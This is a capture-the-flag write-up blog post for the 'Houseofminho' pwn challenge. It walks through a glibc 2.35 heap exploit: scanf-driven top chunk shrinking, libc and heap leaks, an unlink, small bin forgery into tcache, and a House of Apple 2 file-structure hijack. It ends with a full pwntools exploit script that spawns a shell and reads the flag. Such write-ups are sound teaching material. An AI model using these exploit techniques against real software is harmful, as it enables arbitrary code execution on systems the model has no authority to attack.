First, glibc 2.35 already prevents a chunk in the tcache bin from being malloc’d one extra time — that is, if the count at the corresponding slot is 0, it won’t be allocated out. This rules out the method of directly overflowing into fd to achieve arbitrary allocation.

```
p = malloc(0x40)free(p)p = malloc(0x80)free(p)p = malloc(0x40) // re-allocate the 0x40 chunk aboveread(0, p, 0x80) // overflow into the fd of the 0x80 chunk below, and shrink its sizefree(p)p = malloc(0x80)free(p) // since the size was shrunk above, freeing it here won't go into the 0x90 binp = malloc(0x80) // allocating again here would give an arbitrary address on older tcache versions, but not on 2.35
```

**The approach above does not work!** After the operations above, the count at the 0x90 slot is already 0, so the next `malloc(0x80)` will not take from the 0x90 tcache, and arbitrary allocation cannot be achieved.

![image-20231117232223970](./images/02.webp)

However, the approach above gives us an idea: by freeing multiple times and malloc’ing 0x40 again, we can get back the first chunk and write 0x80 bytes — this overflow is very reliable. Moreover, we can modify the size of the next chunk to bypass the tcache and allocate the 0x90 chunk multiple times. Now we need to modify the count value of the tcache bin managing 0x90, so that arbitrary allocation becomes possible. But this is very hard to do. How? Dear reader, keep reading.

# Information Gathering

How do we leak libc? How do we leak the heap address?

## Leaking the Libc Address

First, we need to use a House of Orange technique: shrink the size of the Top Chunk, then request a large chunk so that the Top Chunk gets placed into the unsorted bin. Afterwards, we can use the overflow to overwrite the size and leak the libc address.

But there’s a huge problem here! The Top Chunk needs to be 0x1000-aligned, and the existing heap plus 0x40 or 0x80 can never be aligned to 0x1000. What can we do?

Here we need to mention that without `setbuf(stdin, 0);`, when scanf reads a long input, it internally calls malloc, realloc, and free. If the scanf input data is 0x1000 bytes in size, the following calls occur:

```c
p = malloc(0x800);p = realloc(p, 0x1000);p = realloc(p, 0x2000);free(p)
```

With this we can carry out the Top Chunk attack. Below is the exp for leaking libc, which also repairs the corrupted size:

```python
add(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
```

The heap layout at this point is as follows:

![image-20231118000114704](./images/03.webp)

Why are there two 0x10 chunks below? To understand that, we need to look at the unsorted bin checks.

In `_int_malloc` there is this piece of code:

```c
while ((victim = unsorted_chunks (av)->bk) != unsorted_chunks (av))        {          bck = victim->bk;          size = chunksize (victim);          mchunkptr next = chunk_at_offset (victim, size);
          if (__glibc_unlikely (size <= CHUNK_HDR_SZ)              || __glibc_unlikely (size > av->system_mem))            malloc_printerr ("malloc(): invalid size (unsorted)");          if (__glibc_unlikely (chunksize_nomask (next) < CHUNK_HDR_SZ)              || __glibc_unlikely (chunksize_nomask (next) > av->system_mem))            malloc_printerr ("malloc(): invalid next size (unsorted)");          if (__glibc_unlikely ((prev_size (next) & ~(SIZE_BITS)) != size))            malloc_printerr ("malloc(): mismatching next->prev_size (unsorted)");          if (__glibc_unlikely (bck->fd != victim)              || __glibc_unlikely (victim->fd != unsorted_chunks (av)))            malloc_printerr ("malloc(): unsorted double linked list corrupted");          if (__glibc_unlikely (prev_inuse (next)))            malloc_printerr ("malloc(): invalid next->prev_inuse (unsorted)");
```

To summarize:

1. Check whether the `size` field of the current chunk in the unsorted bin is valid, i.e. whether `0x10 <= size <= system_mem`.
2. Check whether the `size` of the physically adjacent next chunk is valid, i.e. whether `0x10 <= size <= system_mem`.
3. Check whether the `prev_size` of the physically adjacent next chunk equals our own `size`.
4. Check whether the current pointer’s `bck->fd` equals itself, and whether its own `fd` is a specific address inside `main_arena`.
5. Finally, check whether the `prev_inuse` of the physically adjacent next chunk is `0`.

So if, under normal logic, the Top Chunk is freed into the unsorted bin, it means all current memory should have been allocated. If it is placed into the unsorted bin as-is, checks 2, 3, and 5 above would fail or overflow. To prevent this from happening, we need to set up two small sentinel chunks below. Chunk A’s role is to satisfy checks 2, 3, and 5 above, setting key data such as prev_size, while **Chunk B’s role is to prevent Chunk A from being merged via unlink**. Chunk B’s `prev_inuse` flag is 1, indicating that Chunk A is in use, so no unlink happens. Otherwise the unlink would error out (imagine: without Chunk B, Chunk A would appear unused; if you allocated a chunk exactly the size of the current unsorted bin chunk and then freed it, a backward-merge unlink would be triggered, and due to problems with Chunk A’s fd and bk pointers, the program would crash).

![image-20231118001409448](./images/04.webp)

At this point, let’s push this onto our mental stack — the unsorted bin layout above will be used later. Let’s get back to leaking.

## Leaking the Heap Address

Leaking the heap address is relatively simple. After directly freeing the current chunk, since the fd pointer of the tcache bin is protected by `REVEAL_PTR`, the first chunk in the tcache bin has an fd of 0, but after encryption it becomes `0 ^ (heap_addr >> 12)`, so we can directly leak the heap address.

```c
#define PROTECT_PTR(pos, ptr) \  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))#define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
```

The exp for leaking and repairing is as follows (this exp follows on from the libc leak):

```python
... # continues from the libc leak abovefree()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")# the following two lines are only a temporary fix to make the heap layout look nicer; they can be removed in the real attackfree()add(1, b"a" * 0x40 + p64(0) + p64(0x91))
```

Now the heap address and libc address information has been collected! Let’s see what the heap looks like now:

![image-20231118002652903](./images/05.webp)

The chunks we currently control are marked in the figure. Why “controllable”? Because of the tcache, and because we can only hold one chunk at a time, alternating free and malloc only lets us control these two memory regions (? How should we make use of these two memory regions? Dear reader, push this onto your mental stack and keep reading.)

![image-20231118002710057](./images/06.webp)

# The Exploitation Attack

Information gathering is finally over, and the heap has become unrecognizable. So where is our attack entry point?

## Small bin -> Tcache bin

The answer is the `Small bin`!

Why choose the Small bin? Reading the source code tells us that the Small bin has a chance of moving chunks into the Tcache. When does that happen? In malloc, if a request hits the management of a certain size in the Small bin, all remaining chunks of that size are taken out one by one and placed into the Tcache until the Tcache is full.

```c
if (in_smallbin_range (nb))    {      idx = smallbin_index (nb);      bin = bin_at (av, idx);
      if ((victim = last (bin)) != bin)        {          bck = victim->bk;    if (__glibc_unlikely (bck->fd != victim))      malloc_printerr ("malloc(): smallbin double linked list corrupted");          set_inuse_bit_at_offset (victim, nb);          bin->bk = bck;          bck->fd = bin;
          if (av != &main_arena)      set_non_main_arena (victim);          check_malloced_chunk (av, victim, nb);#if USE_TCACHE    /* While we're here, if we see other chunks of the same size,       stash them in the tcache.  */    size_t tc_idx = csize2tidx (nb);    if (tcache != NULL && tc_idx < mp_.tcache_bins)      {        mchunkptr tc_victim;
        /* While bin not empty and tcache not full, copy chunks over.  */        while (tcache->counts[tc_idx] < mp_.tcache_count         && (tc_victim = last (bin)) != bin)    {      if (tc_victim != 0)        {          bck = tc_victim->bk;          set_inuse_bit_at_offset (tc_victim, nb);          if (av != &main_arena)      set_non_main_arena (tc_victim);          bin->bk = bck;          bck->fd = bin;
          tcache_put (tc_victim, tc_idx); // !!!!!! note: placed into the tcache here              }    }      }#endif          void *p = chunk2mem (victim);          alloc_perturb (p, bytes);          return p;        }    }
```

That is, this part of the code. In the code below, `bin` is the position of the current small bin. It walks backward via the bk index, unlinks each chunk one by one, and places them into the Tcache bin:

```c
while (tcache->counts[tc_idx] < mp_.tcache_count && (tc_victim = last (bin)) != bin) {      if (tc_victim != 0) {          bck = tc_victim->bk;          set_inuse_bit_at_offset (tc_victim, nb);          if (av != &main_arena)            set_non_main_arena (tc_victim);          bin->bk = bck;          bck->fd = bin;
          tcache_put (tc_victim, tc_idx); // !!!!!! note: placed into the tcache here        }    }}
```

The goal is clear: to hit the small bin we first need to bypass the Tcache, meaning `Tcache[0x90]` must not contain any freed chunk, and we need one `malloc(0x80)`. So the small bin size we forge also needs to be 0x90.

## Feasibility Discussion of Forging a Small bin (0x90)

How do we forge a 0x90-sized Small bin chunk? A chunk enters the Small bin from the Unsorted bin. How?

1. There is a free 0x90-sized chunk in the Unsorted bin.
2. Malloc a chunk larger than 0x90 — `size >= 0x90 && malloc(size)` — and it must not hit the Tcache.

Condition 2 is fairly easy to satisfy, again using the scanf trick.

For our current heap layout, we can only control the size field of the 0x90 chunk (see the heap layout picture after the leaks above). What can we do with that position? The answer is quite clear: **forge an Unsorted bin!**

Let’s first discuss whether this is feasible. Our controllable overflow space is `0x80 - 0x40 = 0x40`, and this 0x40 bytes of space covers the `prev_size` and `size` fields of the next chunk, as well as part of the chunk contents. Suppose we can enlarge the size field of the 0x90 chunk in the figure above and successfully free it — it would then enter the unsorted bin. **But at this point we cannot finish setting up the two small sentinel chunks**, because the following layout would be needed:

```
     | prev_size |  size  |     +--------------------+0x00 |           |  0x50  |0x10 |           |        |    -- start of controllable region     +--------------------+   <- Unsorted bin0x50 |           |  0x91  |0x90 |           |        |0xD0 |           |        |    -- end of controllable region     +--------------------+0xE0 |           |  0x10  |    -- Chunk A     +--------------------+0xF0 |           |  0x11  |    -- Chunk B     +--------------------+
```

(“Controllable” here means: via malloc(0x40) we can write 0x80 bytes forward, and via malloc(0x80) we can also write 0x80 bytes; in the example above the total controllable length is `0x80*2 - 0x40 = 0xC0`.)

But the controllable space is nowhere near enough to set up Chunks A and B below. What can we do? How long does our controllable region need to be?

After racking my brain for several hours, I noticed that we seem to have wasted 0x40 bytes of the 0x50 chunk. What to do?

## Extending the Overflow Distance with Unlink

Here we can use the Unlink technique to make the Unsorted bin merge backward. First we construct the following layout:

```
     | prev_size |  size      |     +------------------------+0x00 |           |  0x50      |0x10 | fd        |  bk        |    -- start of controllable region0x20 |           |  0x31      |0x30 | fake fd   |  fake bk   |     +------------------------+0x50 | 0x30      |  0x?0      |    -- set prev_inuse to 0 here0x90 |           |            |0xD0 |           |            |    -- end of controllable region     +------------------------+
```

This way, when the chunk below is freed, a backward merge happens, extending the controllable overflow distance.

Now let’s re-examine the controllable length: after modifying the layout inside the Unsorted bin, we find the controllable distance is now completely sufficient for the layout!

```
     | prev_size |  size      |     +------------------------+0x00 |           |  0x50      |0x10 | fd        |  bk        |    -- start of controllable region     +------------------------+0x20 |           |  0x91      |    <- Unsorted bin0x90 |           |            |     +------------------------+0xB0 |           |  0x10      |    -- Chunk A     +------------------------+0xC0 |           |  0x11      |    -- Chunk B     +------------------------+0xD0 |           |            |    -- end of controllable region
```

(Look closely at the three layout diagrams above: the start and end offsets of the controllable region never change — only the utilization improves after the Unlink.)

How do we implement Unlink?

We only need to satisfy the following conditions:

```c
p->fd = p;p->bk = p;next(p)->prev_inuse = 0;next(p)->prev_size = p->size;
```

to bypass this check in the source code:

```c
  mchunkptr fd = p->fd;  mchunkptr bk = p->bk;  if (__builtin_expect (fd->bk != p || bk->fd != p, 0))    malloc_printerr ("corrupted double-linked list");
```

But wait — there’s still one problem. To carry out the unlink attack, we need to free a large chunk into the Unsorted bin. That means we need to enlarge the size of the original 0x90 chunk, and we need to satisfy the free checks for the Unsorted bin — in other words, we should try to avoid entering the backward-merge path (because the only space we control is `[0x10, 0xD0]` above). So how do we do it? Dear reader, push this onto your mental stack once more — everything is about to come together. Keep reading!

## Forging the Unsorted Bin

Let’s review the current heap layout once more. We can see that below the current unsorted bin there is a 0x10 chunk and a 0x11 chunk. Suppose there were some way to overwrite the 0x90 chunk with what is circled by the red boxes below. And is there a way to make the prev_inuse after the 0x11 chunk below become 1? (Why 1? To prevent merging.)

![image-20231118013645858](./images/07.webp)

When can we modify the content of the bottommost chunk? The answer is again `scanf`!

scanf’s buffer is allocated on the heap. If the buffer is large enough, can we write some data right past the size field of the 0x11 chunk? How much do we write?

`0x33`!!! Because this ASCII character is `3`, which is the menu option for free. When do we write it? At the very, very beginning, of course, when the heap is still nice and “clean”.

Testing shows that before all other operations, sending 0xd58 characters of `0` followed by one character `3` does the trick:

```python
def free3(len):    io.sendlineafter(b"> ", b"0" * (len-1) + b"3")
free3(0xd59) # this corrupts the size field of the chunk after the 0x11 chunkadd(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()add(1, b"a" * 0x40 + p64(0) + p64(0x91))
```

Let’s look at what the heap looks like now:

![image-20231118014409013](./images/08.webp)

WoW!! Corruption successful! Now we can successfully forge the Unsorted bin. With a slight tweak to the code we get:

```python
free3(0xd59)add(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()# here we tweak the size field of the 0x90 chunk — no longer repairing it, but forging itadd(1, b"a" * 0x40 + p64(0) + p64(0xd01))free()add(2, b"aaaa")free()
```

Now we can see that our Fake Chunk has been placed into the unsorted bin just as we wished!

![image-20231118014647807](./images/09.webp)

## Carrying Out the Unlink Attack and the Small bin Forgery Attack

Thank you for patiently reading this far. I believe your mental stack is about to overflow, and we have finally reached the step where we pop it.

Implementing the Unlink attack from above, with a slight tweak the exp becomes:

```python
free3(0xd59)add(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()# here we modify the content for the unlink attackadd(1, b"a" * 0x10 + p64(0) + p64(0x31) + p64(heap_base+0x2c0) * 2 +  b"a" * 0x10 + p64(0x30) + p64(0xd00))free()add(2, b"aaaa")free()
```

At this point the heap no longer looks so pretty.

![image-20231118015159589](./images/10.webp)

Looking at it this way, we can see the unlink was carried out successfully: the first chunk in the Unsorted bin went from 0xd00 to 0xd30.

Next, we carry out the Small bin forgery attack, tweaking the exp once more:

```python
free3(0xd59)add(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()add(1, b"a" * 0x10 + p64(0) + p64(0x31) + p64(heap_base+0x2c0) * 2 +  b"a" * 0x10 + p64(0x30) + p64(0xd00))free()# this time we tweak here, adding the setup of Chunks A and B mentioned aboveadd(2, b"a" * 0x50 + p64(0x90) + p64(0x10) + p64(0x00) + p64(0x11))free()# here we start modifying the Unsorted bin contents, forging a Small-bin-sized chunk inside the Unsorted binadd(1, flat({    0x10: 0,    0x18: 0x91,    0x20: heap_base + 0x380,    0x28: libc_base + 0x219ce0,}, filler=b"\x00"))show2(0x1000) # this triggers the move from Unsorted bin into Small binfree()
```

Let’s verify the heap structure once more! It entered the Small bin perfectly!!!

![image-20231118015627633](./images/11.webp)

Next, we need to forge a chain of multiple 0x90 chunks inside the Small bin, so that when another malloc(0x80) hits the small bin, they get placed into the Tcache bin.

## Modifying the Small bin

First we need to know how much we can modify: 0x80 bytes. However, excluding the fd and bk positions of the tcache bin, only 0x70 bytes remain controllable. In other words, we need to forge as many 0x90 chunks as possible within those 0x70 bytes and chain them together.

We can only forge 3 chunks of 0x90. How?

You can refer to the forgery method shown in the figure below — you can see the bk links form a chain here:

![houseofminho_smallbin](./images/12.webp)

Note the fd setting at the red Chunk position: it needs to bypass the check in the small bin (source code below). Whether the fd of the yellow and green chunks needs to be set is left for the readers to discuss.

```c
    if (__glibc_unlikely (bck->fd != victim))      malloc_printerr ("malloc(): smallbin double linked list corrupted");
```

So let’s tweak the exp slightly:

```python
free3(0xd59)add(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()add(1, b"a" * 0x10 + p64(0) + p64(0x31) + p64(heap_base+0x2c0) * 2 +  b"a" * 0x10 + p64(0x30) + p64(0xd00))free()add(2, b"a" * 0x50 + p64(0x90) + p64(0x10) + p64(0x00) + p64(0x11))free()add(1, flat({    0x10: 0,    0x18: 0x91,    0x20: heap_base + 0x380,    0x28: libc_base + 0x219ce0,}, filler=b"\x00"))show2(0x1000)free()
# here we add the Small bin forgeryadd(1, flat({    0x10 : {            0x00: 0,            0x08: 0x91,            0x10: heap_base + 0x2c0,            0x18: heap_base + 0x2c0 + 0x30,
            0x30: 0,            0x38: 0x91,            0x40: heap_base + 0x2c0,            0x48: heap_base + 0x2c0 + 0x50,
            0x50: 0,            0x58: 0x91,            0x60: heap_base + 0x2c0 + 0x30,            0x68: libc_base + 0x219d60        }    }, filler=b"\x00"))free()
```

The heap layout at this point is as follows:

![image-20231118021620888](./images/13.webp)

You can see an error appears, but it’s not a big deal — the source code traverses via BK, and at the BK positions there are indeed 3 Chunks.

Now we can malloc(0x80) to hit the Small bin’s 0x90 once:

```python
add(2, b"aaaa")free()
```

And now the heap becomes like the picture below! WoW — we can control the fd pointer at the Tcache bin 0x90 slot! And the count at the 0x90 slot is now 3!!!

![image-20231118022002073](./images/14.webp)

The dawn of victory is right in front of us. Next up: House of Apple 2!

## House of Apple 2

For a House of Apple 2 tutorial, see <https://bbs.kanxue.com/thread-273832.htm> — huge respect to the author, Orz.

After my tuning, the layout can be simplified to the following:

```python
system = 0x50d60 + libc_basefake_file = flat({    0x0: b"  sh;",    0x28: system,    0xa0: fake_file_addr-0x10, # wide data    0x88: fake_file_addr+0x100, # just needs to be writable with zeroed memory    0xD0: fake_file_addr+0x28-0x68, # wide data vtable    0xD8: libc_base + 0x2160C0, # vtable}, filler=b"\x00")
```

We need to adjust this to our current situation. First, we need to extend the controllable space once more. The method is simple: since the Tcache bin count is 3, we can first forge an fd pointing onto the heap, and then forge our way into `_IO_list_all`.

(Why not hijack the Tcache bin management structure itself? Because we can only hold one chunk — we must free and then malloc again to control the next one. Once we hijack the tcache management structure, without a proper size field in place, a successful free is impossible.)

Since the controllable size range needs to be 0xe0 bytes long, our first chunk needs to be extended once. Using the 0x50 chunk above to overflow and modify the 0x90 tcache below, the layout becomes as shown below. This way, when Chunk 1 is allocated, we are guaranteed to control Chunk 2’s fd, the attack can continue, and the controllable range is extended to 0xf0, making the attack viable. Chunk 1’s size is changed to 0x71 to prevent it from going into the 0x90 bin after free, which would make the following chunks impossible to retrieve.

![houseofminho_tcachebin](./images/15.webp)

With this simple setup, after finally attacking `_IO_list_all`, the House of Apple 2 attack is complete.

# Full Exp

```python
from pwn import *
context.log_level = 'info'context.arch = 'amd64'# io = process("./minho")io = remote("127.0.0.1", 5000)tob = lambda x: str(x).encode()
def add(size, content):    io.sendlineafter(b"> ", b"1")    io.sendlineafter(b"Size [1=small / 2=big]: ", tob(size))    io.sendafter(b"Data: ", content)
def add2(size_content, content):    io.sendlineafter(b"> ", b"1")    io.sendlineafter(b"Size [1=small / 2=big]: ", size_content)    io.sendafter(b"Data: ", content)
def show():    io.sendlineafter(b"> ", b"2")
def show2(len):    io.sendlineafter(b"> ", b"0" * (len-1) + b"2")
def show3(len):    io.sendlineafter(b"> ", b"0" * (len-1) + b"2" + b"\x00")
def free():    io.sendlineafter(b"> ", b"3")
def free3(len):    io.sendlineafter(b"> ", b"0" * (len-1) + b"3")
free3(0xd59) # see the section "Forging the Unsorted Bin" above for what this line does
# for this information-gathering part, see the section "Information Gathering" aboveadd(1, b"a" * 0x48 + p64(0xd11))show2(0x1000)free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)libc_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) - 0x219ce0log.success(f"libc_base : {libc_base:#x}")free()add(1, b"a" * 0x48 + p64(0xcf1))
free()add(2, b"a")free()add(1, b"aaaa")free()add(2, b"aaaa")free()add(1, b"a" * 0x50)show()io.recvuntil(b"Data: " + b"a" * 0x50)heap_base = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00")) << 12log.success(f"heap_base : {heap_base:#x}")free()
# see the section "Carrying Out the Unlink Attack and the Small bin Forgery Attack" aboveadd(1, b"a" * 0x10 + p64(0) + p64(0x31) + p64(heap_base+0x2c0) * 2 +  b"a" * 0x10 + p64(0x30) + p64(0xd00))free()add(2, b"a" * 0x50 + p64(0x90) + p64(0x10) + p64(0x00) + p64(0x11))free()add(1, flat({    0x10: 0,    0x18: 0x91,    0x20: heap_base + 0x380,    0x28: libc_base + 0x219ce0,}, filler=b"\x00"))
show2(0x1000)free()
# see the section "Modifying the Small bin" aboveadd(1, flat({    0x10 : {            0x00: 0,            0x08: 0x91,            0x10: heap_base + 0x2c0,            0x18: heap_base + 0x2c0 + 0x30,
            0x30: 0,            0x38: 0x91,            0x40: heap_base + 0x2c0,            0x48: heap_base + 0x2c0 + 0x50,
            0x50: 0,            0x58: 0x91,            0x60: heap_base + 0x2c0 + 0x30,            0x68: libc_base + 0x219d60        }    }, filler=b"\x00"))free()add(2, b"aaaa")free()_IO_list_all = libc_base + 0x21a680system = 0x50d60 + libc_base
fake_file = heap_base + 0x2e0# see the explanation in the House of Apple 2 section aboveadd(1, b"a"*0x10+p64(0) + p64(0x71) + p64((heap_base + 0x2d0 + 0x70)^((heap_base)>>12)))free()# here we set up House of Apple 2add(2, flat({    0x0+0x10: b"  sh;",    0x28+0x10: system,    0x68: 0x71,    0x70: _IO_list_all ^((heap_base)>>12),}, filler=b"\x00"))free()add(2, flat({    0xa0-0x60: fake_file-0x10,    0xd0-0x60: fake_file+0x28-0x68,    0xD8-0x60: libc_base + 0x2160C0, # jumptable}, filler=b"\x00"))free()add(2, p64(fake_file))pause(1)io.sendline(b"0")pause(1)io.sendline(b"cat /flag*")
io.interactive()
```

![image-20231118024517191](./images/16.webp)

Flag obtained — that’s a wrap! 🎉

[Black Hat 2023] Pwn Houseofminho Csome writeup

<https://blog.csome.cc/p/houseofminho-wp/>

作者

Csome

发布于

2023-11-18

许可协议

[CC BY-SA 3.0](https://creativecommons.org/licenses/by-sa/3.0/)

[[2023春秋杯冬季赛]Pwn HouseofSome wp](/p/houseofsome-ichunqiu/) [Bring back the stack attack -- House of some一种高版本glibc的利用思路](/p/house-of-some/)

© 2026 Csome. All Rights Reserved. /
[RSS](/rss.xml) /
[Sitemap](/sitemap-index.xml)
Powered by
[Astro](https://astro.build) &
[Fuwari](https://github.com/saicaca/fuwari)
